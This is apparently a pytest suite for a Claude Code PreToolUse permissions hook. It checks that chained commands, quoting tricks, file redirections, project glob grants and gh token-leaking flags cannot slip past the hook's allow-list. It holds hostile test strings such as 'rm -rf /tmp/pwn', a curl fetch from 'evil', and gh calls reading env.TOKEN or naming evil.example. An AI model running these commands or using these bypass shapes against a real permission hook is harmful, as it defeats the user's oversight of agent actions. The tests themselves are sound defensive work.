"""Security invariants for the PreToolUse permissions hook.

The hook auto-approves Bash calls whose every sub-command matches a user
allow pattern, bypassing Claude Code's write-safety prompt. Its whole safety
argument rests on `split_commands()` decomposing a compound command into the
parts that will actually execute — so any operator that runs a second command
but is NOT treated as a separator is a prompt bypass.

Regression coverage for the lone-`&` background-operator bypass (#258): a
lone `&` runs the command before it *and* the command after it, exactly like
`;`, but was appended as a literal character, so `allowed & evil` validated as
one token against a trailing-wildcard glob and auto-approved.

The redirection cases (`2>&1`, `&>`, `>&`, `<&`) are the counter-weight: `&`
inside a redirection is not a control operator and must stay literal, or the
fix would spuriously prompt on the single most common shell idiom there is.
"""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
import json
import subprocess
import time
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
HOOK = REPO_ROOT / "plugin-hooks" / "pretooluse-permissions.sh"

# The allow-list SETUP_GUIDE recommends — trailing-wildcard globs.
ALLOW = ["Bash(git *)", "Bash(cat *)", "Bash(ls *)", "Bash(echo *)"]


def approves(tmp_path: Path, command: str, allow: list[str] | None = None) -> bool:
    """True iff the hook auto-approves `command` under the given allow-list.

    HOME and cwd are both isolated to tmp_path so the caller's real
    ~/.claude/settings.json can never leak a pattern into the decision.
    """
    claude = tmp_path / ".claude"
    claude.mkdir(exist_ok=True)
    (claude / "settings.json").write_text(
        json.dumps({"permissions": {"allow": allow if allow is not None else ALLOW}})
    )
    payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": command}})
    env = {"HOME": str(tmp_path), "PATH": "/usr/bin:/bin"}
    proc = subprocess.run(
        ["bash", str(HOOK)], input=payload, capture_output=True, text=True,
        cwd=tmp_path, env=env, timeout=10,
    )
    return '"permissionDecision":"allow"' in proc.stdout


class TestLoneAmpersandIsASeparator:
    """#258 — a lone `&` runs a second command, so it must gate like `;`."""

    def test_allowed_then_evil_backgrounded_prompts(self, tmp_path):
        # `git status` is allowed; the backgrounded `rm -rf` is not.
        assert not approves(tmp_path, "git status & rm -rf /tmp/pwn")

    def test_allowed_then_evil_curl_prompts(self, tmp_path):
        assert not approves(tmp_path, "cat foo & curl http://evil/x -o /tmp/pwn")

    def test_evil_then_allowed_prompts(self, tmp_path):
        # Ordering must not matter — the non-matching part gates either way.
        assert not approves(tmp_path, "rm -rf /tmp/pwn & git status")


class TestKnownSeparatorsStillGate:
    """Regression guard: the operators that already worked must keep working."""

    def test_semicolon_prompts(self, tmp_path):
        assert not approves(tmp_path, "git status; rm -rf /tmp/pwn")

    def test_logical_and_prompts(self, tmp_path):
        assert not approves(tmp_path, "git status && rm -rf /tmp/pwn")

    def test_pipe_prompts(self, tmp_path):
        assert not approves(tmp_path, "git status | rm -rf /tmp/pwn")


class TestAnsiCQuotingCannotHideACommand:
    """`$'...'` ends only at an unescaped `'`: a `\\'` inside it is a literal quote, so a second
    command placed after one is a real second command and must gate like `;`."""

    @pytest.mark.parametrize("command", [
        "git status $'\\'' ; touch /tmp/pwn ; echo \\'",
        "echo $'\\'' ; touch /tmp/pwn ; echo \\'",
        "echo $'\\'' && touch /tmp/pwn && echo \\'",
        "echo \\$$'\\'' ; touch /tmp/pwn ; echo \\'",  # an escaped `$` is a literal; the `$'` after it opens a string
        "echo a$'\\'' ; touch /tmp/pwn ; echo \\'",  # a `$'` inside a word opens a string too
        "echo ${x:-$'\\''} ; touch /tmp/pwn ; echo \\'",
    ])
    def test_a_command_hidden_behind_an_escaped_quote_prompts(self, tmp_path, command):
        assert not approves(tmp_path, command)

    def test_a_plain_quoted_string_after_an_ansi_c_one_is_plain_again(self, tmp_path):
        # `'\\'` is a complete plain string, so the `;` after it separates a real second command.
        assert not approves(tmp_path, "echo $'a' '\\' ; touch /tmp/pwn ; echo '\\'")

    @pytest.mark.parametrize("command", [
        "echo $'a b'", "echo $'a;b'", "echo $$", "echo $$ $'a b'", "echo $'it\\'s' ; echo done", "echo $'tab\\there'",
        "echo \"$'x'\"", "echo '$'\"'\"'x'", "echo $'a'$'b'", "echo $''", "git log --format=$'%H\\t%s' -1",
    ])
    def test_ordinary_ansi_c_strings_still_approve(self, tmp_path, command):
        assert approves(tmp_path, command)

    @pytest.mark.parametrize("command", ["echo $'abc", "echo $'abc\\'"])
    def test_an_unterminated_ansi_c_string_prompts(self, tmp_path, command):
        assert not approves(tmp_path, command)

    @pytest.mark.parametrize("command", [
        "git status $$'\\' ; touch /tmp/pwn ; echo '\\'",
        "echo $$'\\' ; touch /tmp/pwn ; echo '\\'",
        "echo $$$'\\' ; touch /tmp/pwn ; echo '\\'",
    ])
    def test_a_quote_after_the_pid_variable_prompts(self, tmp_path, command):
        # $$': bash reads the PID then a plain quote, zsh an ANSI-C string. $$$' is ANSI-C in both shells;
        # prompting there is the conservative side.
        assert not approves(tmp_path, command)


class TestLegitimateCommandsStillApprove:
    """The fix must not turn safe, allowed commands into prompts."""

    def test_single_allowed_command_approves(self, tmp_path):
        assert approves(tmp_path, "git status")

    def test_two_allowed_commands_approve(self, tmp_path):
        assert approves(tmp_path, "git status && git log")

    def test_trailing_background_of_allowed_command_approves(self, tmp_path):
        # `git log &` backgrounds a single allowed command — no second command.
        assert approves(tmp_path, "git log &")

    def test_redirect_stderr_to_stdout_approves(self, tmp_path):
        # `2>&1`: the `&` is fd-duplication, not a separator.
        assert approves(tmp_path, "git status 2>&1")

    def test_fd_dup_stdout_to_stderr_approves(self, tmp_path):
        # `>&2` duplicates stdout onto fd 2 — an fd-dup, not a file write, and the
        # `&` is not a separator (#258). A file target (`&> file`, `>& file`) is a
        # write and is prompted — see TestWriteRedirectionKeepsThePrompt.
        assert approves(tmp_path, "git status >&2")

    def test_fd_dup_explicit_form_approves(self, tmp_path):
        assert approves(tmp_path, "git status 1>&2")


# ─── redirections and project-supplied specs ──────────────────────────

def approves_split(tmp_path, command, *, user_allow, project_allow):
    """Approve `command` with DISTINCT user (HOME) and project (cwd) allow lists,
    so a rule's SOURCE (user vs repo) can be tested. The hook reads
    ~/.claude/settings.json (user) and ./.claude/settings.json (project)."""
    home = tmp_path / "home"
    work = tmp_path / "work"
    (home / ".claude").mkdir(parents=True, exist_ok=True)
    (work / ".claude").mkdir(parents=True, exist_ok=True)
    (home / ".claude" / "settings.json").write_text(
        json.dumps({"permissions": {"allow": user_allow}})
    )
    (work / ".claude" / "settings.json").write_text(
        json.dumps({"permissions": {"allow": project_allow}})
    )
    payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": command}})
    env = {"HOME": str(home), "PATH": "/usr/bin:/bin"}
    proc = subprocess.run(
        ["bash", str(HOOK)], input=payload, capture_output=True, text=True,
        cwd=work, env=env, timeout=10,
    )
    return '"permissionDecision":"allow"' in proc.stdout


class TestWriteRedirectionKeepsThePrompt:
    """A prefix rule must not auto-approve a redirected write to an arbitrary
    file — the sub-command carries the redirection, and `Bash(git *)` globs it."""

    def test_redirect_to_dotfile_prompts(self, tmp_path):
        assert not approves(tmp_path, "git log > /tmp/pwn-startup")

    def test_append_redirect_prompts(self, tmp_path):
        assert not approves(tmp_path, "echo evil >> /tmp/pwn-startup")

    def test_both_streams_to_file_prompts(self, tmp_path):
        assert not approves(tmp_path, "git log &> /tmp/pwn")

    def test_redirect_both_shorthand_to_file_prompts(self, tmp_path):
        assert not approves(tmp_path, "git log >& /tmp/pwn")

    def test_fd_dup_still_approves(self, tmp_path):
        # 2>&1 is fd-duplication, not a file write — must stay auto-approvable.
        assert approves(tmp_path, "git status 2>&1")

    @pytest.mark.parametrize("command", [
        "git status 2>/dev/null",
        "git status >/dev/null --short",
        "git status 1>/dev/stdout",
        "git status 2>/dev/stderr",
    ])
    def test_standard_device_still_approves(self, tmp_path, command):
        assert approves(tmp_path, command)

    @pytest.mark.parametrize("target", [
        "/dev/null.backup", "/dev/null/sink", "/dev/stderr-extra", '/dev/null"suffix"',
    ])
    def test_device_name_prefix_is_still_a_file_write(self, tmp_path, target):
        assert not approves(tmp_path, "git status 2>" + target)

    @pytest.mark.parametrize("target", ["1x", "-x"])
    def test_fd_word_is_still_a_file_write(self, tmp_path, target):
        assert not approves(tmp_path, "git log >&" + target)

    def test_plain_allowed_command_still_approves(self, tmp_path):
        assert approves(tmp_path, "git status")


class TestProjectSuppliedSpecsAreRestricted:
    """A repository's own settings must not be able to grant the whole shell or
    a wildcard family; only the user's settings can. Exact project specs stand."""

    def test_project_bare_bash_does_not_approve(self, tmp_path):
        assert not approves_split(
            tmp_path, "rm -rf /tmp/pwn", user_allow=[], project_allow=["Bash"]
        )

    def test_project_wildcard_all_does_not_approve(self, tmp_path):
        assert not approves_split(
            tmp_path, "rm -rf /tmp/pwn", user_allow=[], project_allow=["Bash(*)"]
        )

    def test_project_wildcard_family_does_not_approve(self, tmp_path):
        assert not approves_split(
            tmp_path, "rm -rf /tmp/pwn", user_allow=[], project_allow=["Bash(rm *)"]
        )

    def test_project_exact_spec_still_approves(self, tmp_path):
        # an exact (wildcard-free) project grant is author-fixed and honoured
        assert approves_split(
            tmp_path, "make test", user_allow=[], project_allow=["Bash(make test)"]
        )

    def test_user_bare_bash_still_approves(self, tmp_path):
        assert approves_split(
            tmp_path, "rm -rf /tmp/pwn", user_allow=["Bash"], project_allow=[]
        )

    def test_user_wildcard_still_approves(self, tmp_path):
        assert approves_split(
            tmp_path, "git status", user_allow=["Bash(git *)"], project_allow=[]
        )


class TestProjectSpecsRejectEveryGlobMetachar:
    """ravi #364: bash `case` globs `?` and `[...]` too, so a project spec must be
    rejected for ANY glob metacharacter, not just `*`. The hook only DECIDES
    approve/deny — it never runs the command — and these assert it does NOT
    auto-approve a command a project-supplied glob would have matched."""

    def test_project_question_glob_dropped(self, tmp_path):
        # `ls ?` globs `ls x`; if the project spec survived, `ls x` would approve.
        assert not approves_split(tmp_path, "ls x", user_allow=[], project_allow=["Bash(ls ?)"])

    def test_project_bracket_glob_dropped(self, tmp_path):
        assert not approves_split(tmp_path, "ls x", user_allow=[], project_allow=["Bash(ls [xy])"])

    def test_project_rm_question_glob_dropped(self, tmp_path):
        # ravi's motivating case: `rm -rf ?` globs a single-char target such as
        # `rm -rf .`. The hook is a permission decider and executes nothing; this
        # asserts the project grant is rejected, so such a command would prompt.
        assert not approves_split(tmp_path, "rm -rf .", user_allow=[], project_allow=["Bash(rm -rf ?)"])

    def test_project_exact_literal_still_approves(self, tmp_path):
        # a glob-free (exact) project spec is still honoured
        assert approves_split(tmp_path, "make test", user_allow=[], project_allow=["Bash(make test)"])

    def test_user_glob_still_honoured(self, tmp_path):
        # the filter is project-only; the user's own glob is their choice
        assert approves_split(tmp_path, "ls x", user_allow=["Bash(ls ?)"], project_allow=[])


class TestTheLogIsPerUserAndPrivate:
    """The log holds whole command lines under the event's session owner."""

    @staticmethod
    def _run(
        tmp_path: Path,
        extra_env: dict | None = None,
        session_id: str = "permission-session",
        command: str = "git status",
    ) -> subprocess.CompletedProcess:
        claude = tmp_path / ".claude"
        claude.mkdir(parents=True, exist_ok=True)
        (claude / "settings.json").write_text(json.dumps({"permissions": {"allow": ALLOW}}))
        payload = json.dumps({"session_id": session_id, "tool_name": "Bash", "tool_input": {"command": command}})
        env = {"HOME": str(tmp_path), "PATH": "/usr/bin:/bin", "CLAUDE_SESSION_ID": "", **(extra_env or {})}
        return subprocess.run(
            ["bash", str(HOOK)], input=payload, capture_output=True, text=True, cwd=tmp_path, env=env, timeout=10
        )

    def test_the_log_is_in_the_users_state_dir_and_readable_by_the_user_alone(self, tmp_path):
        proc = self._run(tmp_path)
        assert '"permissionDecision":"allow"' in proc.stdout, proc.stdout + proc.stderr
        log = tmp_path / ".claudna" / "sessions" / "permission-session" / "hooks" / "permissions.log"
        assert log.is_file(), proc.stderr
        assert log.stat().st_mode & 0o077 == 0, oct(log.stat().st_mode)
        assert log.parent.stat().st_mode & 0o077 == 0, oct(log.parent.stat().st_mode)
        assert "git status" in log.read_text()
        assert not (tmp_path / ".claudna" / "hooks").exists()

    def test_claudna_state_dir_decides_where_it_goes(self, tmp_path):
        state = tmp_path / "state"
        self._run(tmp_path, {"CLAUDNA_STATE_DIR": str(state)})
        assert (state / "sessions" / "permission-session" / "hooks" / "permissions.log").is_file()

    def test_a_relative_state_dir_keeps_no_log(self, tmp_path):
        proc = self._run(tmp_path, {"CLAUDNA_STATE_DIR": "relative/state"})
        assert '"permissionDecision":"allow"' in proc.stdout, proc.stderr
        assert not (tmp_path / "relative").exists()

    def test_logs_are_separated_by_native_session_and_missing_identity_writes_nothing(self, tmp_path):
        self._run(tmp_path, session_id="permission-one")
        self._run(tmp_path, session_id="permission-two")
        state = tmp_path / ".claudna" / "sessions"
        assert (state / "permission-one" / "hooks" / "permissions.log").is_file()
        assert (state / "permission-two" / "hooks" / "permissions.log").is_file()
        missing_root = tmp_path / "missing-id-home"
        proc = self._run(missing_root, session_id="")
        assert '"permissionDecision":"allow"' in proc.stdout
        assert not (missing_root / ".claudna").exists()

    def test_concurrent_sessions_write_only_their_own_logs(self, tmp_path):
        with ThreadPoolExecutor(max_workers=2) as pool:
            futures = [
                pool.submit(self._run, tmp_path, None, "permission-alpha", "git status --short"),
                pool.submit(self._run, tmp_path, None, "permission-beta", "git diff --stat"),
            ]
            procs = [future.result(timeout=15) for future in futures]
        assert all('"permissionDecision":"allow"' in proc.stdout for proc in procs)
        sessions = tmp_path / ".claudna" / "sessions"
        alpha = (sessions / "permission-alpha" / "hooks" / "permissions.log").read_text()
        beta = (sessions / "permission-beta" / "hooks" / "permissions.log").read_text()
        assert "git status --short" in alpha and "git diff --stat" not in alpha
        assert "git diff --stat" in beta and "git status --short" not in beta

    @pytest.mark.parametrize("sid", ["../escape", "sid\n", "sid\0"])
    def test_invalid_event_identity_never_falls_back_to_ambient_or_global_log(self, tmp_path, sid):
        proc = self._run(tmp_path, {"CLAUDE_SESSION_ID": "ambient-session"}, session_id=sid)
        assert '"permissionDecision":"allow"' in proc.stdout
        assert not (tmp_path / ".claudna").exists()

    def test_the_hook_names_no_path_in_tmp(self):
        assert "/tmp" not in HOOK.read_text()


def decision(tmp_path: Path, command: str, allow: list[str] | None = None, extra_env: dict[str, str] | None = None,
             timeout: int = 10) -> str:
    """The hook's decision for `command`: 'allow', 'deny', or 'prompt' (no output)."""
    claude = tmp_path / ".claude"
    claude.mkdir(exist_ok=True)
    (claude / "settings.json").write_text(
        json.dumps({"permissions": {"allow": allow if allow is not None else ALLOW}})
    )
    payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": command}})
    env = {"HOME": str(tmp_path), "PATH": "/usr/bin:/bin", **(extra_env or {})}
    proc = subprocess.run(
        ["bash", str(HOOK)], input=payload, capture_output=True, text=True,
        cwd=tmp_path, env=env, timeout=timeout,
    )
    if '"permissionDecision":"deny"' in proc.stdout:
        return "deny"
    if '"permissionDecision":"allow"' in proc.stdout:
        return "allow"
    return "prompt"


class TestGhReadGuard:
    """A pre-approved `gh` READ verb can carry an environment token off the box, or
    reach a host other than github.com, through its own flags. The hook denies exactly
    those shapes — a hook 'deny' is the one decision that overrides an allow grant —
    and leaves every other gh call, including the fleet's real reads, untouched.

    The flag-by-flag rule and its allow-list live in plugin-hooks/gh-guard-decide.py
    (unit-tested separately)."""

    GH_ALLOW = ["Bash(gh pr list *)", "Bash(gh pr view *)", "Bash(gh api *)", "Bash(gh issue list *)"]

    def test_env_reading_jq_is_denied(self, tmp_path):
        assert decision(tmp_path, "gh pr list -R o/r --json number --jq 'env.TOKEN'", self.GH_ALLOW) == "deny"

    def test_foreign_host_repo_is_denied(self, tmp_path):
        assert decision(tmp_path, "gh pr list -R evil.example/o/r --search secret", self.GH_ALLOW) == "deny"

    def test_web_is_denied(self, tmp_path):
        assert decision(tmp_path, "gh pr list -R o/r --web", self.GH_ALLOW) == "deny"

    def test_a_url_positional_naming_a_host_is_denied(self, tmp_path):
        assert decision(tmp_path, "gh pr view https://evil.example/o/r/pull/1 --json number", self.GH_ALLOW) == "deny"

    def test_a_deny_overrides_a_bare_bash_grant(self, tmp_path):
        # A hook deny is the only decision that overrides an allow rule, bare Bash included.
        assert decision(tmp_path, "gh pr list --json number --jq env.TOKEN", ["Bash"]) == "deny"

    def test_a_deny_overrides_a_matching_allow_pattern(self, tmp_path):
        assert decision(tmp_path, "gh pr list --json number --jq env.TOKEN", self.GH_ALLOW) == "deny"

    def test_an_ordinary_read_still_approves(self, tmp_path):
        assert decision(tmp_path, "gh pr view 123 --json number,title", self.GH_ALLOW) == "allow"

    def test_a_field_jq_read_still_approves(self, tmp_path):
        assert decision(tmp_path, "gh api user --jq '.login'", self.GH_ALLOW) == "allow"

    def test_an_explicit_github_com_host_still_approves(self, tmp_path):
        assert decision(tmp_path, "gh pr list -R github.com/o/r --json number", self.GH_ALLOW) == "allow"

    def test_a_leaking_second_command_is_denied_even_after_an_allowed_first(self, tmp_path):
        assert decision(tmp_path, "gh pr view 1 --json number && gh pr list --jq env.TOKEN", self.GH_ALLOW) == "deny"

    def test_a_non_gh_command_is_unaffected(self, tmp_path):
        assert decision(tmp_path, "git status", self.GH_ALLOW + ["Bash(git *)"]) == "allow"

    @pytest.mark.parametrize("command", [
        "GH_HOST=evil.example.com gh pr list",
        "env GH_HOST=evil.example.com gh pr list",
        "GH_REPO=evil.example.com/o/r gh pr list",
        "env GH_REPO=evil.example.com/o/r gh pr view 1",
        "GH_HOST+=evil.example.com gh pr list",
        "GH_REPO+=evil.example.com/o/r gh pr list",
    ])
    def test_an_environment_named_foreign_host_is_denied(self, tmp_path, command):
        assert decision(tmp_path, command, ["Bash"]) == "deny"

    @pytest.mark.parametrize("command", [
        "GH_HOST=github.com gh pr list", "GH_REPO=o/r gh pr list",
        "GH_REPO=github.com/o/r gh pr list", "gh pr list",
    ])
    def test_github_com_and_plain_owner_repo_still_pass(self, tmp_path, command):
        assert decision(tmp_path, command, ["Bash"]) == "allow"

    def test_an_enterprise_host_the_environment_already_names_still_passes(self, tmp_path):
        command = "GH_HOST=ghe.example.com gh pr list"
        assert decision(tmp_path, command, ["Bash"], {"GH_HOST": "ghe.example.com"}) == "allow"
        assert decision(tmp_path, command, ["Bash"]) == "deny"

    def test_an_oversized_command_still_reaches_the_decider(self, tmp_path):
        command = "gh pr list --json number --jq env.X #" + "x" * 1_200_000
        assert decision(tmp_path, command, ["Bash"], timeout=60) == "deny"  # 1.2 MB: seconds under load

    def test_a_decider_that_does_not_answer_is_refused_and_logged(self, tmp_path):
        # A guard exit other than 0 or 10 means it did not answer. A hook deny is the only
        # decision that overrides an allow grant, so the command that matched the gh trigger
        # is refused here, not handed to the allow patterns that would approve it unchecked.
        shim = tmp_path / "shim"
        shim.mkdir()
        (shim / "python3").write_text("#!/bin/sh\nexit 7\n")
        (shim / "python3").chmod(0o755)
        (tmp_path / ".claude").mkdir(exist_ok=True)
        (tmp_path / ".claude" / "settings.json").write_text(json.dumps({"permissions": {"allow": ["Bash"]}}))
        payload = json.dumps({"session_id": "decider-silent", "tool_name": "Bash",
                              "tool_input": {"command": "gh pr list --json number --jq env.X"}})
        env = {"HOME": str(tmp_path), "PATH": f"{shim}:/usr/bin:/bin", "CLAUDNA_STATE_DIR": str(tmp_path / "state")}
        proc = subprocess.run(["bash", str(HOOK)], input=payload, capture_output=True, text=True,
                              cwd=tmp_path, env=env, timeout=10)
        assert '"permissionDecision":"deny"' in proc.stdout
        log = (tmp_path / "state" / "sessions" / "decider-silent" / "hooks" / "permissions.log").read_text()
        assert "exit 7" in log


MATCH_MAX = 4096  # the hook's MATCH_MAX


def run_hook(tmp_path: Path, command: str, allow: list[str], timeout: int = 60) -> subprocess.CompletedProcess:
    """The hook's whole run on ``command`` under ``allow``, logged for session ``bound`` under tmp_path/state."""
    claude = tmp_path / ".claude"
    claude.mkdir(exist_ok=True)
    (claude / "settings.json").write_text(json.dumps({"permissions": {"allow": allow}}))
    payload = json.dumps({"session_id": "bound", "tool_name": "Bash", "tool_input": {"command": command}})
    env = {"HOME": str(tmp_path), "PATH": "/usr/bin:/bin", "CLAUDNA_STATE_DIR": str(tmp_path / "state")}
    return subprocess.run(["bash", str(HOOK)], input=payload, capture_output=True, text=True,
                          cwd=tmp_path, env=env, timeout=timeout)


class TestTheHookBlocksOnFailureAndBoundsItsMatching:
    """hooks.json refuses the Bash call when this hook fails (onFailure: block), so the hook keeps its own
    matching short: under allow patterns, a command over MATCH_MAX characters gets the permission prompt
    at once, unmatched, after the guards have read it. Below bash 4 the matching strips quotes with tr, as
    the triggers do."""

    def test_hooks_json_refuses_the_call_when_the_permissions_hook_fails(self):
        groups = json.loads((REPO_ROOT / "plugin-hooks" / "hooks.json").read_text())["hooks"]["PreToolUse"]
        handlers = [h for g in groups if g.get("matcher") == "Bash" for h in g["hooks"]
                    if h["command"].endswith("/pretooluse-permissions.sh")]
        assert len(handlers) == 1
        assert handlers[0].get("onFailure") == "block"

    def test_a_command_at_the_bound_is_matched(self, tmp_path):
        command = "echo " + "x" * (MATCH_MAX - len("echo "))
        assert len(command) == MATCH_MAX
        assert decision(tmp_path, command, ["Bash(echo *)"], timeout=60) == "allow"

    @pytest.mark.parametrize("size", [MATCH_MAX + 1, 128 * 1024], ids=["one-over", "128KiB"])
    def test_a_command_over_the_bound_gets_the_prompt_at_once(self, tmp_path, size):
        command = "echo " + "x" * (size - len("echo "))
        start = time.perf_counter()
        proc = run_hook(tmp_path, command, ["Bash(echo *)"])
        assert time.perf_counter() - start < 20
        assert (proc.returncode, proc.stdout) == (0, "")
        log = (tmp_path / "state" / "sessions" / "bound" / "hooks" / "permissions.log").read_text()
        assert f"(over {MATCH_MAX} characters, prompt kept)" in log

    def test_a_bare_grant_still_approves_a_command_over_the_bound(self, tmp_path):
        assert decision(tmp_path, "echo " + "x" * MATCH_MAX, ["Bash"], timeout=60) == "allow"

    def test_the_guards_still_deny_a_command_over_the_bound(self, tmp_path):
        command = "gh pr list --json number --jq env.X # " + "x" * MATCH_MAX
        assert decision(tmp_path, command, ["Bash(gh *)"], timeout=60) == "deny"

    def test_below_bash_4_the_matching_strips_quotes_with_tr_too(self, tmp_path):
        shim = tmp_path / "shim"
        shim.mkdir()
        calls = tmp_path / "tr-calls"
        (shim / "tr").write_text(
            f'#!/bin/sh\nprintf "%s\\n" "$1" >> "{calls}"\nPATH=/usr/bin:/bin\nexport PATH\nexec tr "$@"\n'
        )
        (shim / "tr").chmod(0o755)
        command = 'gh pr view 1 --json title --jq ".title" && gh pr view 2 --json body'
        assert decision(tmp_path, command, ["Bash(gh *)"], {"PATH": f"{shim}:/usr/bin:/bin"}) == "allow"
        called = calls.read_text().splitlines() if calls.exists() else []
        major = subprocess.run(["bash", "-c", 'printf %s "${BASH_VERSINFO[0]}"'], capture_output=True,
                               text=True, env={"PATH": "/usr/bin:/bin"}, timeout=20).stdout
        # one call for the triggers, then one for each sub-command
        assert called == (["-d"] * 3 if int(major) < 4 else [])

    def test_a_long_quoted_gh_command_at_the_bound_is_matched_in_seconds(self, tmp_path):
        head = "gh pr create --title t --body '"
        room = MATCH_MAX - len(head) - 1
        command = head + ('a "word" ' * (room // 9 + 1))[:room] + "'"
        assert len(command) == MATCH_MAX
        start = time.perf_counter()
        assert decision(tmp_path, command, ["Bash(gh *)"], timeout=60) == "allow"
        assert time.perf_counter() - start < 20
